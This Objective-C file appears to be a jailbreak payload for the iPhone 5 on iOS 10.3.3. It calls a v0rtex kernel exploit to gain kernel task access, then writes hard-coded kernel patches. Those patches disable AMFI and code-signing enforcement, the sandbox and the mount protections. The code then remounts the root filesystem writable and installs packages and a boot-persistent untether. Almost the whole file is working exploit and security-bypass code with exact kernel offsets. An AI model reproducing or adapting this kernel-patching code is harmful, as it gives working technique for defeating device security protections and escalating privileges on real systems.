#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <sys/stat.h>
#import <spawn.h>
#import <sys/wait.h>
#import <sys/mount.h>
#import <sys/mman.h>
#import <string.h>
#import <stdlib.h>
#import <CommonCrypto/CommonDigest.h>
#import "v0rtex.h"
#import "offsets.h"

extern char **environ;
extern kptr_t g_v0_self_proc;
extern int extract_tgz(const char *archive, const char *dst);
extern kern_return_t mach_vm_read_overwrite(vm_map_t, mach_vm_address_t, mach_vm_size_t, mach_vm_address_t, mach_vm_size_t*);
extern kern_return_t mach_vm_write(vm_map_t, mach_vm_address_t, vm_offset_t, mach_msg_type_number_t);
extern kern_return_t mach_vm_protect(vm_map_t, mach_vm_address_t, mach_vm_size_t, boolean_t, vm_prot_t);
extern kern_return_t mach_vm_remap(vm_map_t, mach_vm_address_t *, mach_vm_size_t, mach_vm_offset_t, int, vm_map_t, mach_vm_address_t, boolean_t, vm_prot_t *, vm_prot_t *, vm_inherit_t);

struct item { const char *name; const char *sha256; };
static struct item items[] = {
    { "apt7-lib_0.7.25.3-14_iphoneos-arm.deb",    "b8aaa55d81cce0e30efdcc044d375d583d6294123c99266c89db7a54e37f1ef7" },
    { "apt7-key_0.7.25.3-3_iphoneos-arm.deb",     "5f96dcc9778aea3d5f0a02a035f14426d257c2ffe328984c8226b48ae03b77ff" },
    { "berkeleydb_4.6.21-5_iphoneos-arm.deb",     "6754bcc64405a837c900040420838378d81e9e1df8ea70ae50ed4f91a33d8971" },
    { "apt7_0.7.25.3-9_iphoneos-arm.deb",         "09e9b0dba087ee93385b8591f3d2e0005d78187e95d8633525fd92cf045f69ab" },
    { "com.breakfast.app_1.1.0_iphoneos-arm.deb", "a5c59216c997290d17bbb596525e14694a7b6aef8e3c7d7f25e105191c291f5f" },
    { "com.staturnz.procyon_1.0_iphoneos-arm.deb", "a186d1499a1ef1d04503795922a2e041ab35f67b51f625c9bd47c93d8bcd2614" },
    { "__procyon.tar", "a6df790704240615d3e6583fd5b7c1d425d6f741dd5a0692e66d6bd2481db761" },
};
#define NITEMS (sizeof(items)/sizeof(items[0]))

static unsigned char *g_data;
static unsigned g_len;
static int g_prot_test;
static int g_prot_mode;

static const char *STAGE0_NAME = "__stage0.tar";
static const char *PROCYON_NAME = "__procyon.tar";
static const char *PROCYON_SHA = "a6df790704240615d3e6583fd5b7c1d425d6f741dd5a0692e66d6bd2481db761";
static const char *STAGE0_SHA = "77c94f1b56ddfa19b5f575dce196e2b83fc3aff10e9f697b8ffd3740c02f46ca";
static const char *sha_for(const char *name, size_t n)
{
    if (strlen(STAGE0_NAME) == n && memcmp(STAGE0_NAME, name, n) == 0) return STAGE0_SHA;
    if (strlen(PROCYON_NAME) == n && memcmp(PROCYON_NAME, name, n) == 0) return PROCYON_SHA;
    for (unsigned i = 0; i < NITEMS; i++)
        if (strlen(items[i].name) == n && memcmp(items[i].name, name, n) == 0)
            return items[i].sha256;
    return NULL;
}

static int sha256_ok(const unsigned char *p, size_t n, const char *hex)
{
    unsigned char d[CC_SHA256_DIGEST_LENGTH];
    CC_SHA256(p, (CC_LONG)n, d);
    char got[CC_SHA256_DIGEST_LENGTH * 2 + 1];
    for (int i = 0; i < CC_SHA256_DIGEST_LENGTH; i++) sprintf(got + i * 2, "%02x", d[i]);
    return strcmp(got, hex) == 0;
}

static int write_all(const char *path, const unsigned char *p, size_t n)
{
    int fd = open(path, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd < 0) return -errno;
    size_t off = 0;
    while (off < n) {
        ssize_t w = write(fd, p + off, n - off);
        if (w <= 0) { int e = -errno; close(fd); return e; }
        off += (size_t)w;
    }
    close(fd);
    return 0;
}

static int run(char *const argv[], const char *logpath)
{
    posix_spawn_file_actions_t fa;
    posix_spawn_file_actions_init(&fa);
    if (logpath) {
        posix_spawn_file_actions_addopen(&fa, 1, logpath, O_CREAT | O_WRONLY | O_APPEND, 0644);
        posix_spawn_file_actions_addopen(&fa, 2, logpath, O_CREAT | O_WRONLY | O_APPEND, 0644);
    }
    pid_t pid = 0;
    int rc = posix_spawn(&pid, argv[0], &fa, NULL, argv, environ);
    posix_spawn_file_actions_destroy(&fa);
    if (rc != 0) return -rc;
    int st = 0;
    if (waitpid(pid, &st, 0) < 0) return -errno;
    return WIFEXITED(st) ? WEXITSTATUS(st) : 128 + WTERMSIG(st);
}

static uint32_t le32(const unsigned char *p)
{
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}


/* --- procyon-compatible kernel patches (iPhone5,1 / 10.3.3) -------------
   Offsets below are procyon's patch table for this exact kernel build
   (xnu-3789.70.16~4, S5L8950X).  They are physical addresses based at
   KERNEL_PHYS_BASE; the kernel is mapped at KERNEL_PHYS_BASE + slide. */
#define KERNEL_PHYS_BASE 0x80001000u
#define P_MOUNT_PATCH 0x801030e2u
#define P_PROC_ENFORCE 0x803fe20cu
#define P_ICHD1 0x80391428u
#define P_ICHD2 0x80437ea0u

static uint32_t kslide_of(kptr_t kbase) { return (uint32_t)(kbase - KERNEL_PHYS_BASE); }
static uint32_t kva_of(kptr_t kbase, uint32_t pa) { return pa + kslide_of(kbase); }

static int kread32(task_t tfp0, kptr_t kbase, uint32_t pa, uint32_t *out)
{
    mach_vm_size_t got = 0;
    kern_return_t kr = mach_vm_read_overwrite(tfp0, (mach_vm_address_t)kva_of(kbase, pa), 4,
                                              (mach_vm_address_t)out, &got);
    return (kr == KERN_SUCCESS && got == 4) ? 0 : -1;
}

/* Kernel text is mapped read-only.  A bare mach_vm_write to it is not a
   clean error: the store faults in the kernel and panics (observed at
   mount_patch+1, far=0x...30e3).  Make the page writable first; if that
   fails, do not write. */
static int kprotect_ex(task_t tfp0, kptr_t kbase, uint32_t pa, unsigned n,
                       vm_prot_t prot, boolean_t maximum)
{
    mach_vm_address_t lo = kva_of(kbase, pa) & ~0xfffu;
    mach_vm_address_t hi = (kva_of(kbase, pa) + n + 0xfffu) & ~0xfffu;
    kern_return_t kr = mach_vm_protect(tfp0, lo, hi - lo, maximum, prot);
    return kr == KERN_SUCCESS ? 0 : -1;
}
static int kprotect(task_t tfp0, kptr_t kbase, uint32_t pa, unsigned n, vm_prot_t prot)
{
    return kprotect_ex(tfp0, kbase, pa, n, prot, FALSE);
}

static int kwrite_buf(task_t tfp0, kptr_t kbase, uint32_t pa, const void *buf, unsigned n)
{
    if (kprotect(tfp0, kbase, pa, n, VM_PROT_READ | VM_PROT_WRITE | VM_PROT_EXECUTE) != 0)
        return -2;
    kern_return_t kr = mach_vm_write(tfp0, (mach_vm_address_t)kva_of(kbase, pa),
                                     (vm_offset_t)buf, (mach_msg_type_number_t)n);
    return kr == KERN_SUCCESS ? 0 : -1;
}

static int kwrite8(task_t tfp0, kptr_t kbase, uint32_t pa, uint8_t v)
{ return kwrite_buf(tfp0, kbase, pa, &v, 1); }
static int kwrite16(task_t tfp0, kptr_t kbase, uint32_t pa, uint16_t v)
{ return kwrite_buf(tfp0, kbase, pa, &v, 2); }
static int kwrite32(task_t tfp0, kptr_t kbase, uint32_t pa, uint32_t v)
{ return kwrite_buf(tfp0, kbase, pa, &v, 4); }

/* Runtime kernel VA (already slid) read/write. */
static int kvread32(task_t tfp0, kptr_t va, uint32_t *out)
{
    mach_vm_size_t got = 0;
    kern_return_t kr = mach_vm_read_overwrite(tfp0, (mach_vm_address_t)va, 4,
                                              (mach_vm_address_t)out, &got);
    return (kr == KERN_SUCCESS && got == 4) ? 0 : -1;
}
static int kvwrite32(task_t tfp0, kptr_t va, uint32_t v)
{
    kern_return_t kr = mach_vm_write(tfp0, (mach_vm_address_t)va, (vm_offset_t)&v, 4);
    return kr == KERN_SUCCESS ? 0 : -1;
}

/* Root mount via our own proc: open("/") -> filedesc -> vnode -> v_mount.
   Offsets are procyon's for this kernel (10.3.3 / armv7). */
static kptr_t root_mount_addr(task_t tfp0)
{
    if (!g_v0_self_proc) return 0;
    chdir("/");
    int fd = open("/", O_RDONLY);
    if (fd < 0) return 0;
    uint32_t p_fd = 0, ofiles = 0, fproc = 0, fglob = 0, vnode = 0, vmount = 0;
    int ok = kvread32(tfp0, g_v0_self_proc + 0x9c, &p_fd) == 0 && p_fd &&
             kvread32(tfp0, p_fd + 0x0, &ofiles) == 0 && ofiles &&
             kvread32(tfp0, ofiles + (uint32_t)fd * 4, &fproc) == 0 && fproc &&
             kvread32(tfp0, fproc + 0x8, &fglob) == 0 && fglob &&
             kvread32(tfp0, fglob + 0x28, &vnode) == 0 && vnode &&
             kvread32(tfp0, vnode + 0x84, &vmount) == 0 && vmount;
    close(fd);
    return ok ? (kptr_t)vmount : 0;
}



static void patch_mount(task_t tfp0, kptr_t kbase)
{
    uint32_t before = 0, after = 0;
    kread32(tfp0, kbase, P_MOUNT_PATCH, &before);
    /* unpatched 0xf01ad040 (beq) -> patched 0xf01ae040 (b).  Without this
       guard a second write to the now read-only text panics the kernel. */
    if (((before >> 8) & 0xff) == 0xe0) {
        NSLog(@"TESSERA-MOUNTPATCH already=0x%08x", (unsigned)before);
        return;
    }
    int r = kwrite8(tfp0, kbase, P_MOUNT_PATCH + 1, 0xe0);
    kread32(tfp0, kbase, P_MOUNT_PATCH, &after);
    NSLog(@"TESSERA-MOUNTPATCH w=%d before=0x%08x after=0x%08x", r, (unsigned)before, (unsigned)after);
}


/* AMFI / cs enforcement patches, same bytes procyon applies at boot. */
#define P_MAPFORIO 0x80cca184u
#define P_PID_CHECK 0x802d8cd4u
#define P_LOCKED_TASK 0x8002a90cu
#define P_SBCALL_DBG 0x80fc2ff4u
#define P_SB_DISABLE 0x80fc28dau
#define P_KCONF_STUB 0x80cd204cu
#define P_RET1_GADGET 0x80016c1fu
#define P_CS_REQUIRE_LV 0x8025f646u
#define P_CSOPS 0x8027f29au
#define P_AMFI_CSFLAGS 0x807ea066u
#define P_AMFI_CRED 0x807ea040u
#define P_AMFI_VNODE_SIG 0x807eaf8cu
#define P_AMFI_ENT 0x807e9a98u
#define P_AMFI_VNODE_EXEC 0x807eb3ccu

static int knop16(task_t tfp0, kptr_t kbase, uint32_t pa, unsigned count)
{
    int bad = 0;
    for (unsigned i = 0; i < count; i++)
        if (kwrite16(tfp0, kbase, pa + i * 2, 0xbf00) != 0) bad++;
    return bad;
}

static int apply_amfi_patches(task_t tfp0, kptr_t kbase)
{
    uint32_t enforce = 0;
    if (kread32(tfp0, kbase, P_PROC_ENFORCE, &enforce) == 0 && enforce == 0) {
        NSLog(@"TESSERA-AMFI already patched");
        return 0;
    }
    static const unsigned char csflags_blob[18] = {
        0x21, 0xf4, 0x7c, 0x51, 0x20, 0x46, 0x41, 0xf0, 0x80,
        0x61, 0x41, 0xf0, 0x0f, 0x01, 0xca, 0xf8, 0x00, 0x10
    };
    int bad = 0;

    bad += kwrite32(tfp0, kbase, P_PROC_ENFORCE, 0) != 0;
    bad += kwrite32(tfp0, kbase, P_ICHD1, 1) != 0;
    bad += kwrite32(tfp0, kbase, P_ICHD2, 1) != 0;
    bad += kwrite32(tfp0, kbase, 0x800844e2u, 0x0b01f04fu) != 0;   /* vm_fault_enter */
    bad += kwrite32(tfp0, kbase, 0x8008b8ecu, 0xbf00bf00u) != 0;   /* vm_map_enter */
    bad += kwrite16(tfp0, kbase, P_CS_REQUIRE_LV, 0x2000) != 0;
    bad += kwrite32(tfp0, kbase, P_CSOPS, 0xbf00bf00u) != 0;
    bad += kwrite16(tfp0, kbase, P_CSOPS + 4, 0xbf00) != 0;
    bad += kwrite8(tfp0, kbase, P_MOUNT_PATCH + 1, 0xe0) != 0;
    bad += kwrite32(tfp0, kbase, P_MAPFORIO, 0xbf002000u) != 0;
    bad += kwrite32(tfp0, kbase, P_MAPFORIO + 4, 0xbf00bf00u) != 0;
    bad += kwrite32(tfp0, kbase, P_KCONF_STUB, P_RET1_GADGET + kslide_of(kbase)) != 0;
    bad += kwrite32(tfp0, kbase, P_SBCALL_DBG, 0xbf00bf00u) != 0;
    bad += kwrite16(tfp0, kbase, P_PID_CHECK, 0xbf00) != 0;
    bad += kwrite16(tfp0, kbase, P_SB_DISABLE, 0xbf00) != 0;
    bad += kwrite8(tfp0, kbase, P_LOCKED_TASK + 1, 0xe0) != 0;

    bad += kwrite_buf(tfp0, kbase, P_AMFI_CSFLAGS, csflags_blob, sizeof csflags_blob) != 0;
    bad += knop16(tfp0, kbase, P_AMFI_CRED, 2);
    bad += kwrite8(tfp0, kbase, P_AMFI_CRED + 5, 0xe0) != 0;
    bad += knop16(tfp0, kbase, P_AMFI_VNODE_SIG, 10);
    bad += knop16(tfp0, kbase, P_AMFI_ENT, 3);
    bad += kwrite16(tfp0, kbase, P_AMFI_ENT + 6, 0x2001) != 0;
    bad += knop16(tfp0, kbase, P_AMFI_VNODE_EXEC, 6);

    /* Last: our text-write primitive is mach_vm_protect, so keep that
       function unpatched until every other site is done. */
    bad += kwrite32(tfp0, kbase, 0x8009199cu, 0xbf00bf00u) != 0;   /* vm_map_protect */

    uint32_t a = 0, b = 0;
    kread32(tfp0, kbase, P_AMFI_VNODE_EXEC, &a);
    kread32(tfp0, kbase, P_CSOPS, &b);
    NSLog(@"TESSERA-AMFI bad=%d exec=0x%08x csops=0x%08x slide=0x%x",
          bad, (unsigned)a, (unsigned)b, (unsigned)kslide_of(kbase));
    return bad;
}


static void verify_patches(task_t tfp0, kptr_t kbase)
{
    uint32_t v = 0;
    kread32(tfp0, kbase, 0x801030e2u, &v);  NSLog(@"CHK mount=0x%08x expect f01ae040", v);
    kread32(tfp0, kbase, 0x803fe20cu, &v);  NSLog(@"CHK proc=0x%08x expect 0", v);
    kread32(tfp0, kbase, 0x8025f646u, &v);  NSLog(@"CHK cslv=0x%08x expect 47702000", v);
    kread32(tfp0, kbase, 0x807eb3ccu, &v);  NSLog(@"CHK amfiexec=0x%08x expect bf00bf00", v);
    kread32(tfp0, kbase, 0x807eaf8cu, &v);  NSLog(@"CHK amfisig=0x%08x expect bf00bf00", v);
    kread32(tfp0, kbase, 0x807ea040u, &v);  NSLog(@"CHK amficred=0x%08x expect bf00bf00", v);
    kread32(tfp0, kbase, 0x807ea066u, &v);  NSLog(@"CHK amfiflags=0x%08x expect 517cf421", v);
    kread32(tfp0, kbase, 0x8027f29au, &v);  NSLog(@"CHK csops=0x%08x expect bf00bf00", v);
}

static int remount_rootfs_rw(void)
{
    struct statfs fs;
    if (statfs("/", &fs) != 0) return -errno;
    if (!(fs.f_flags & MNT_RDONLY)) return 0;
    /* hfs MNT_UPDATE takes a char ** to the device path, not a statfs.
       Passing the statfs returns EFAULT (observed as rw=-14). */
    const char *dev = "/dev/disk0s1s1";
    if (mount("hfs", "/", MNT_UPDATE, &dev) != 0) {
        int e = errno;
        NSLog(@"RM update failed errno=%d dev=%s", e, dev);
        return -e;
    }
    struct statfs after;
    if (statfs("/", &after) == 0) {
        NSLog(@"RM after flags=0x%x ro=%d", after.f_flags, !!(after.f_flags & MNT_RDONLY));
        if (after.f_flags & MNT_RDONLY) return -30;   /* EROFS */
    }
    return 0;
}

static kern_return_t v0_cb(task_t tfp0, kptr_t kbase, void *data)
{
    uint32_t magic = 0;
    mach_vm_size_t outsize = 0;
    kern_return_t kr = mach_vm_read_overwrite(tfp0, (mach_vm_address_t)kbase, 4,
                                              (mach_vm_address_t)&magic, &outsize);
    NSLog(@"TESSERA-CB tfp0=0x%x kbase=0x%x kr=%d magic=0x%x uid=%d euid=%d payload=%u",
          (unsigned)tfp0, (unsigned)kbase, (int)kr, magic, getuid(), geteuid(), g_len);

    if (g_prot_test && g_prot_mode != 3) {
        uint32_t before = 0, after = 0;
        kread32(tfp0, kbase, P_MOUNT_PATCH, &before);
        vm_prot_t rwx = VM_PROT_READ | VM_PROT_WRITE | VM_PROT_EXECUTE;
        int p1 = kprotect_ex(tfp0, kbase, P_MOUNT_PATCH, 4, rwx, FALSE);
        NSLog(@"TESSERA-PROTTEST p1=%d", p1);
        int p2 = kprotect_ex(tfp0, kbase, P_MOUNT_PATCH, 4, rwx, TRUE);
        NSLog(@"TESSERA-PROTTEST p2=%d", p2);
        int p3 = kprotect_ex(tfp0, kbase, P_MOUNT_PATCH, 4, rwx, FALSE);
        NSLog(@"TESSERA-PROTTEST p3=%d", p3);
        if (g_prot_test == 1) {
            int w = -1;
            if (p3 == 0) w = kwrite8(tfp0, kbase, P_MOUNT_PATCH + 1, 0xe0);
            kread32(tfp0, kbase, P_MOUNT_PATCH, &after);
            NSLog(@"TESSERA-PROTTEST write=%d before=0x%08x after=0x%08x",
                  w, (unsigned)before, (unsigned)after);
        } else {
            /* Write a harmless __TEXT byte: the uname version string at
               0x8039142c, which is never executed.  Read back through the
               kernel to prove the alias reaches the same physical page. */
            const uint32_t VER = 0x8039142cu;
            uint32_t vbefore = 0, vafter = 0;
            kread32(tfp0, kbase, VER, &vbefore);
            NSLog(@"TESSERA-REMAP pre vbefore=0x%08x", (unsigned)vbefore);
            mach_vm_address_t raddr = 0;
            vm_prot_t cur = VM_PROT_READ | VM_PROT_WRITE, mx = cur;
            uint32_t pva = kva_of(kbase, VER) & ~0xfffu;
            kern_return_t rr = mach_vm_remap(mach_task_self(), &raddr, 0x1000, 0,
                                             VM_FLAGS_ANYWHERE, tfp0, pva, FALSE,
                                             &cur, &mx, VM_INHERIT_NONE);
            int wrote = -1;
            if (rr == KERN_SUCCESS && raddr) {
                volatile unsigned char *q = (volatile unsigned char *)raddr +
                                            (kva_of(kbase, VER) & 0xfff);
                *q = 'X';
                wrote = 0;
            }
            kread32(tfp0, kbase, VER, &vafter);
            NSLog(@"TESSERA-REMAP rr=%d addr=0x%x cur=%d wrote=%d before=0x%08x after=0x%08x",
                  (int)rr, (unsigned)raddr, (int)cur, wrote,
                  (unsigned)vbefore, (unsigned)vafter);
            if (wrote == 0) {
                volatile unsigned char *q = (volatile unsigned char *)raddr +
                                            (kva_of(kbase, VER) & 0xfff);
                *q = 'D';
                kread32(tfp0, kbase, VER, &vafter);
                NSLog(@"TESSERA-REMAP restored=0x%08x", (unsigned)vafter);
            }
        }
        return KERN_SUCCESS;
    }

    if (g_prot_mode == 3) {
        kptr_t mnt = root_mount_addr(tfp0);
        uint32_t fl = 0, fl2 = 0;
        int e1 = mnt ? kvread32(tfp0, mnt + 0x38, &fl) : -1;
        NSLog(@"TESSERA-ROTEST mnt=0x%x selfproc=0x%x read=%d flags=0x%08x",
              (unsigned)mnt, (unsigned)g_v0_self_proc, e1, (unsigned)fl);
        int w = mnt ? kvwrite32(tfp0, mnt + 0x38, fl & ~0x4000u) : -1;
        int e2 = mnt ? kvread32(tfp0, mnt + 0x38, &fl2) : -1;
        NSLog(@"TESSERA-ROTEST clear w=%d read=%d flags=0x%08x", w, e2, (unsigned)fl2);
        int w2 = mnt ? kvwrite32(tfp0, mnt + 0x38, fl) : -1;
        int e3 = mnt ? kvread32(tfp0, mnt + 0x38, &fl2) : -1;
        NSLog(@"TESSERA-ROTEST restore w=%d read=%d flags=0x%08x", w2, e3, (unsigned)fl2);
        return KERN_SUCCESS;
    }

    setenv("PATH", "/usr/bin:/bin:/usr/sbin:/sbin", 1);
    const char *tmp = getenv("TMPDIR");
    if (!tmp) tmp = "/tmp/";
    char dir[512];
    snprintf(dir, sizeof dir, "%stessera", tmp);
    mkdir(dir, 0755);

    verify_patches(tfp0, kbase);
    patch_mount(tfp0, kbase);
    apply_amfi_patches(tfp0, kbase);
    int rw = remount_rootfs_rw();
    NSLog(@"TESSERA-ROOTFS rw=%d dpkg=%d procyon=%d", rw,
          access("/usr/bin/dpkg", X_OK), access("/var/root/procyon/stage3.bin", F_OK));

    if (!g_data || g_len < 8) { NSLog(@"TESSERA-FAIL empty payload"); return KERN_FAILURE; }

    char payload_path[560];
    snprintf(payload_path, sizeof payload_path, "%s/payload.bin", dir);
    NSLog(@"TESSERA-PAYLOAD write %u r=%d", g_len, write_all(payload_path, g_data, g_len));

    char paths[NITEMS][640];
    char stage0_path[640] = {0};
    char procyon_path[640] = {0};
    int npaths = 0;
    size_t off = 0;
    while (off + 4 <= g_len) {
        uint32_t nl = le32(g_data + off); off += 4;
        if (off + nl + 4 > g_len || nl == 0 || nl > 200) { NSLog(@"TESSERA-FAIL bad name len %u", nl); break; }
        char name[201]; memcpy(name, g_data + off, nl); name[nl] = 0; off += nl;
        uint32_t dl = le32(g_data + off); off += 4;
        if (off + dl > g_len) { NSLog(@"TESSERA-FAIL bad data len for %s", name); break; }
        const unsigned char *body = g_data + off; off += dl;
        const char *sha = sha_for(name, nl);
        if (!sha) { NSLog(@"TESSERA-FAIL unknown %s", name); continue; }
        if (!sha256_ok(body, dl, sha)) { NSLog(@"TESSERA-FAIL sha %s", name); continue; }
        if (strncmp(name, "com.staturnz.procyon", 20) == 0 &&
            access("/var/root/procyon/stage3.bin", F_OK) == 0) {
            NSLog(@"TESSERA-SKIP procyon (untether already staged)");
            continue;
        }
        if (strcmp(name, PROCYON_NAME) == 0) {
            snprintf(procyon_path, sizeof procyon_path, "%s/%s", dir, name);
            int wr = write_all(procyon_path, body, dl);
            NSLog(@"TESSERA-PROCYON file n=%u r=%d", dl, wr);
            if (wr != 0) procyon_path[0] = 0;
            continue;
        }
        if (strcmp(name, STAGE0_NAME) == 0) {
            snprintf(stage0_path, sizeof stage0_path, "%s/%s", dir, name);
            int wr = write_all(stage0_path, body, dl);
            NSLog(@"TESSERA-STAGE0 file n=%u r=%d", dl, wr);
            if (wr != 0) stage0_path[0] = 0;
            continue;
        }
        if (npaths >= (int)NITEMS) break;
        snprintf(paths[npaths], sizeof paths[npaths], "%s/%s", dir, name);
        int wr = write_all(paths[npaths], body, dl);
        NSLog(@"TESSERA-DEB %s n=%u r=%d", name, dl, wr);
        if (wr == 0) npaths++;
    }

    if (procyon_path[0] && access("/var/root/procyon/stage3.bin", F_OK) != 0) {
        int er = extract_tgz(procyon_path, "/");
        NSLog(@"TESSERA-STAGE1 extract rc=%d procyon=%d loader=%d",
              er, access("/var/root/procyon/stage3.bin", F_OK),
              access("/usr/libexec/wifiFirmwareLoaderLegacy", F_OK));
    }

    if (stage0_path[0] && (access("/usr/bin/dpkg", X_OK) != 0 ||
        access("/var/tmp/tessera/force-stage0", F_OK) == 0)) {
        NSLog(@"TESSERA-STAGE0 extract start");
        int er = extract_tgz(stage0_path, "/");
        NSLog(@"TESSERA-STAGE0 extract rc=%d dpkg=%d", er, access("/usr/bin/dpkg", X_OK));
    } else {
        NSLog(@"TESSERA-STAGE0 skipped (dpkg=%d)", access("/usr/bin/dpkg", X_OK));
    }

    if (access("/usr/bin/dpkg", X_OK) != 0) {
        if (access("/var/root/procyon/stage3.bin", F_OK) == 0)
            NSLog(@"TESSERA-STAGE1-REBOOT untether staged; reboot, then run again");
        else
            NSLog(@"TESSERA-STAGE1-FAIL untether missing");
        return KERN_SUCCESS;
    }

    if (npaths == 0) { NSLog(@"TESSERA-FAIL no verified debs"); return KERN_FAILURE; }

    char logp[560];
    snprintf(logp, sizeof logp, "%s/install.log", dir);
    unlink(logp);
    char *argv[16];
    int n = 0;
    argv[n++] = "/usr/bin/dpkg"; argv[n++] = "-i";
    argv[n++] = "--force-confdef"; argv[n++] = "--force-confold"; argv[n++] = "--force-depends";
    for (int i = 0; i < npaths; i++) argv[n++] = paths[i];
    argv[n] = NULL;

    int st = -1;
    for (int attempt = 1; attempt <= 3; attempt++) {
        st = run(argv, logp);
        NSLog(@"TESSERA-DPKG attempt %d status=%d", attempt, st);
        if (st == 0) break;
        sleep(2);
    }

    const char *src = "deb http://apps.nnx.fyi/repo/ ./\n";
    mkdir("/etc/apt/sources.list.d", 0755);
    int fd = open("/etc/apt/sources.list.d/breakfast.list", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd >= 0) { (void)!write(fd, src, strlen(src)); close(fd); }

    NSLog(@"TESSERA-DONE dpkg=%d apt=%d breakfast=%d", st,
          access("/usr/bin/apt-get", X_OK),
          access("/Applications/Breakfast.app/Breakfast", X_OK));
    return st == 0 ? KERN_SUCCESS : KERN_FAILURE;
}

__attribute__((visibility("default")))
int run_v0rtex_payload(unsigned char *data, unsigned len)
{
    g_data = data;
    g_len = len;
    offsets_t *off = get_offsets();
    if (!off) { NSLog(@"V0RTEX-NOOFF"); return -1; }
    NSLog(@"V0RTEX-START base=0x%x payload=%u ver=%s", (unsigned)off->base, len, off->version);
    NSLog(@"V0RTEX enter kbase=0x%x", (unsigned)off->base);
    NSLog(@"VSTEP pre-tlog");
    NSLog(@"V0RTEX enter");
    NSLog(@"VSTEP post-tlog");
    kern_return_t kr = v0rtex(off, v0_cb, NULL);
    NSLog(@"VSTEP post-v0rtex kr=%d", (int)kr);
    NSLog(@"V0RTEX-DONE kr=%d", (int)kr);
    return (int)kr;
}

/* Proves the stock-path text primitive: mach_vm_protect(kern_text, RWX)
   then a byte write to mount_patch+1.  Same value the exploit would write,
   so it is a no-op on an already-patched boot. */
__attribute__((visibility("default")))
int tessera_prot_test(void)
{
    g_prot_test = 1; g_prot_mode = 1;
    return run_v0rtex_payload(0, 0);
}

__attribute__((visibility("default")))
int tessera_remap_test(void)
{
    g_prot_test = 2; g_prot_mode = 2;
    return run_v0rtex_payload(0, 0);
}

__attribute__((visibility("default")))
int tessera_rotest(void)
{
    g_prot_mode = 3;
    return run_v0rtex_payload(0, 0);
}

/* Mapper self-test: exercises the relocated image, its binds and file I/O
   without touching the kernel.  Writes a marker in TMPDIR so the host can
   confirm the mapped dylib really ran. */
__attribute__((visibility("default")))
int tessera_map_test(void)
{
    const char *tmp = getenv("TMPDIR");
    if (!tmp) tmp = "/tmp/";
    char path[512];
    snprintf(path, sizeof path, "%stessera-map.log", tmp);
    char line[160];
    int n = snprintf(line, sizeof line, "MAP-ENTRY ok uid=%d euid=%d tmpdir=%s\n",
                     getuid(), geteuid(), tmp);
    int fd = open(path, O_CREAT | O_WRONLY | O_APPEND, 0644);
    if (fd >= 0) { (void)!write(fd, line, (size_t)n); close(fd); }
    NSLog(@"TESSERA-MAP-ENTRY ok uid=%d euid=%d n=%d fd=%d", getuid(), geteuid(), n, fd);
    return 0x5E55E4A;
}

/* Remount diagnostics, run through the JIT mapper. */
__attribute__((visibility("default")))
int tessera_remount_test(void)
{
    struct statfs fs;
    int r1 = statfs("/", &fs);
    int e1 = errno;
    NSLog(@"RM statfs r=%d errno=%d flags=0x%x type=%s dir=%s",
          r1, e1, fs.f_flags, fs.f_fstypename, fs.f_mntonname);

    struct statfs a;
    memcpy(&a, &fs, sizeof a);
    a.f_flags &= ~MNT_RDONLY;
    errno = 0;
    int r2 = mount(a.f_fstypename, a.f_mntonname, MNT_UPDATE, &a);
    int e2 = errno;
    NSLog(@"RM mount(type,dir) r=%d errno=%d", r2, e2);

    errno = 0;
    int r3 = mount("hfs", "/", MNT_UPDATE, &a);
    int e3 = errno;
    NSLog(@"RM mount(hfs,/) r=%d errno=%d", r3, e3);

    struct statfs b;
    if (statfs("/", &b) == 0)
        NSLog(@"RM after flags=0x%x ro=%d", b.f_flags, !!(b.f_flags & MNT_RDONLY));
    return 0x524d;
}


static kern_return_t probe_cb(task_t tfp0, kptr_t kbase, void *data)
{
    NSLog(@"PROBE-CB tfp0=%x kbase=%x", (unsigned)tfp0, (unsigned)kbase);
    return KERN_SUCCESS;
}

__attribute__((visibility("default")))
int tessera_probe(void)
{
    NSLog(@"P1");
    offsets_t *off = get_offsets();
    NSLog(@"P2 off=%x", (unsigned)(off ? off->base : 0));
    if (!off) return 0x70;
    NSLog(@"P3 ver=%s", off->version);
    NSLog(@"P4 tlog");
    NSLog(@"P5 done");
    host_t h = mach_host_self();
    NSLog(@"P6 host=%x", (unsigned)h);
    vm_size_t ps = 0;
    kern_return_t hr = host_page_size(h, &ps);
    NSLog(@"P7 hp r=%d ps=%x", (int)hr, (unsigned)ps);
    void *mA = mmap(NULL, 0x100000, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON, -1, 0);
    NSLog(@"P7c mmap1M=%x", (unsigned)(uintptr_t)mA);
    void *mB = mmap(NULL, 0x10000, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANON, -1, 0);
    NSLog(@"P7d mmap64K=%x", (unsigned)(uintptr_t)mB);
    task_t sf = mach_task_self();
    NSLog(@"P7b self=%x", (unsigned)sf);
    NSLog(@"P8 calling v0rtex");
    kern_return_t vr = v0rtex(off, probe_cb, NULL);
    NSLog(@"P9 v0rtex returned %d", (int)vr);
    return 0x79;
}
